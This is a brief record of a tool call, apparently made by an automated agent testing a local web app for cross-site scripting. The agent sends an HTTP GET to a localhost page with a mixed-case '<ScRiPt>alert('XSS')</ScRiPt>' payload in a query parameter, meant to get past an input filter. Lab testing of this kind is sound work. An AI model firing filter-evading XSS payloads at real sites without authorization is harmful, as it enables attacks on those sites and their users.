# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证嵌套标签或大小写混淆payload是否绕过过滤器触发XSS","directly_call_identifier":"test_nested_tag_xss_vectors","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"test_non_tag_xss_vectors","op":"done"}]}
```

